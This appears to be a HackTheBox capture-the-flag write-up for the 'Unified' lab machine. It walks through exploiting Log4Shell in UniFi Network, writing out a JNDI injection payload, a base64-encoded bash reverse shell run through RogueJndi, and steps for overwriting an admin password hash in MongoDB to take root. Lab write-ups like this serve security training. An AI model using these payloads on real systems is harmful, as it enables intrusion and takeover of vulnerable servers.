# Unified — HackTheBox Writeup

**Platform:** HackTheBox · Starting Point  
**Difficulty:** Very Easy | **OS:** Linux  
**CVE:** CVE-2021-44228 (Log4Shell)  
**Techniques:** Log4Shell · JNDI Injection · RogueJndi · MongoDB manipulation · SSH  
**Date:** February 17, 2026

---

## Overview

Unified is a Linux machine running **UniFi Network**, a Ubiquiti network management application.
The attack exploits **Log4Shell (CVE-2021-44228)** — one of the most critical vulnerabilities ever found — to get a reverse shell via JNDI injection in the login form.

Once inside, privilege escalation happens through **MongoDB**: we find the admin hash, replace it with our own, log into the UniFi panel, and find SSH root credentials stored in the settings.

---

## Vulnerabilities found

- **Log4Shell (CVE-2021-44228)** — UniFi uses Log4j for logging. The vulnerable version doesn't sanitize user input, allowing RCE via JNDI Injection in the `username` field of the login request
- **MongoDB exposed without auth** — running on port 27117, accessible locally, allowing us to read and modify admin credentials
- **SSH root credentials in UniFi settings** — stored in plaintext in the application settings panel

---

## Steps

### 1. Nmap scan

Fast scan on all ports, then detailed scan on what we find:

```bash
nmap -T4 -p- --min-rate 5000 10.129.96.149
nmap -sC -sV -p 8443 10.129.96.149
```

Key result:
```
8443/tcp open  ssl/https  UniFi Network
```

I open the browser and navigate to:
```
https://10.129.96.149:8443/manage/account/login
```

> Accept the expired certificate: Advanced → Accept Risk and Continue

---

### 2. Identifying Log4Shell

UniFi Network uses **Log4j** for logging. The vulnerable version processes JNDI lookup strings inside log messages without sanitizing them.

The attack works by injecting a JNDI payload in the `username` field of the login POST request:

```
${jndi:ldap://ATTACKER_IP:1389/o=tomcat}
```

When Log4j logs the failed login attempt, it processes the string and connects back to our malicious LDAP server.

---

### 3. Setting up RogueJndi

RogueJndi is the tool that creates the malicious LDAP server. It serves a payload that the target will download and execute.

**Compile it:**
```bash
cd ~/rogue-jndi
mvn package -q
```

The reverse shell command I want to execute on the target (base64 encoded):
```
bash -i >& /dev/tcp/10.10.14.119/4444 0>&1
```
Base64: `YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4xMTkvNDQ0NCAwPiYx`

**Terminal 1 — Start RogueJndi:**
```bash
java -jar target/RogueJndi-1.1.jar \
  --command "bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4xMTkvNDQ0NCAwPiYx}|{base64,-d}|{bash,-i}" \
  --hostname "10.10.14.119"
```

Output confirms it's listening:
```
Starting HTTP server on 0.0.0.0:8000
Starting LDAP server on 0.0.0.0:1389
```

---

### 4. Starting the Netcat listener

**Terminal 2:**
```bash
nc -lvnp 4444
```

---

### 5. Injecting the payload with Burp Suite

I configure Firefox proxy → `127.0.0.1:8080`, then in Burp: **Proxy → Intercept ON**.

I navigate to the login page, enter any credentials, and click Login. Burp intercepts the POST request. I send it to the **Repeater**.

In the Repeater I modify the request body, injecting the Log4Shell payload in the `username` field:

```json
{"username":"${jndi:ldap://10.10.14.119:1389/o=tomcat}","password":"admin","remember":false,"strict":true}
```

> Important: everything on one line, no extra spaces.

I click **Send**. The response is `400 Bad Request` — that's normal and expected. What matters is what happens on our terminals.

---

### 6. Shell received

On Terminal 2 (Netcat) I receive the connection:

```
connect to [10.10.14.119] from (UNKNOWN) [10.129.96.149] 60536
unifi@unified:/usr/lib/unifi$
```

Shell obtained as user `unifi`. ✅

I stabilize the shell:
```bash
script /dev/null -c bash
```

---

### 7. User flag

```bash
find / -name user.txt 2>/dev/null
cat /home/michael/user.txt
# USER FLAG OBTAINED ✅
```

---

### 8. Privilege escalation — MongoDB

UniFi stores its admin credentials in a **MongoDB** database running locally on port 27117.

I query the admin collection:

```bash
mongo --port 27117 ace --eval "db.admin.find().forEach(printjson);"
```

I find the `administrator` user with a hashed password in the `x_shadow` field.

Instead of cracking it, I generate a new SHA-512 hash for a password I choose:

```bash
openssl passwd -6 password123
# Output: $6$FpCTUjFrcICi5YkN$CYTSN6...
```

I update the administrator's password directly in the database:

```bash
mongo --port 27117 ace --eval 'db.admin.update({"name":"administrator"},{$set:{"x_shadow":"$6$FpCTUjFrcICi5YkN$CYTSN6.wZSysmsBKaMdpup4BxnCYWr4pvFqnxKrZoYau9FglKqN7tPfFjB4r74OAejCerWJdqb1tVlg2Pr.QT."}})'
# WriteResult({ "nMatched": 1, "nModified": 1 })
```

---

### 9. Logging into the UniFi panel

From my browser:
```
https://10.129.96.149:8443/manage/account/login
Username: administrator
Password: password123
```

Login successful. ✅

---

### 10. Finding SSH root credentials

Inside the UniFi panel I navigate to:
```
Settings → Site → SSH Authentication
```

I find the SSH root credentials stored in plaintext:
```
Username: root
Password: NotACrackablePassword4U2022
```

---

### 11. Root access via SSH

From Kali:

```bash
ssh root@10.129.96.149
# Password: NotACrackablePassword4U2022

cat /root/root.txt
# ROOT FLAG OBTAINED ✅
```

---

## Command summary

```bash
# 1. Scan
nmap -sC -sV -p 8443 10.129.96.149

# 2. Start RogueJndi (Terminal 1)
java -jar target/RogueJndi-1.1.jar \
  --command "bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4xMC4xNC4xMTkvNDQ0NCAwPiYx}|{base64,-d}|{bash,-i}" \
  --hostname "YOUR_VPN_IP"

# 3. Netcat listener (Terminal 2)
nc -lvnp 4444

# 4. Burp Repeater — POST /api/login body:
{"username":"${jndi:ldap://YOUR_VPN_IP:1389/o=tomcat}","password":"admin","remember":false,"strict":true}

# 5. Stabilize shell
script /dev/null -c bash

# 6. User flag
cat /home/michael/user.txt

# 7. MongoDB — find admin
mongo --port 27117 ace --eval "db.admin.find().forEach(printjson);"

# 8. Generate new hash
openssl passwd -6 password123

# 9. Update MongoDB password
mongo --port 27117 ace --eval 'db.admin.update({"name":"administrator"},{$set:{"x_shadow":"YOUR_HASH"}})'

# 10. SSH as root
ssh root@10.129.96.149
# Password: NotACrackablePassword4U2022

# 11. Root flag
cat /root/root.txt
```

---

## Lessons learned

- **Log4Shell** is triggered when Log4j logs a string containing `${jndi:...}` — the library processes it as a lookup and connects to the attacker's LDAP server
- **RogueJndi** acts as the malicious LDAP server, serving a payload that executes our reverse shell on the target
- **MongoDB without authentication** is a common misconfiguration — databases should never be exposed even on localhost without proper access controls
- **Burp Repeater** is essential for modifying and replaying requests; the `400 Bad Request` response doesn't mean the payload failed — it means Log4j logged the error and processed our injection
- **Never store credentials in application settings** — the SSH root password was sitting in plain sight in the UniFi panel

---

*Writeup by Olga · HackTheBox Starting Point · February 17, 2026*
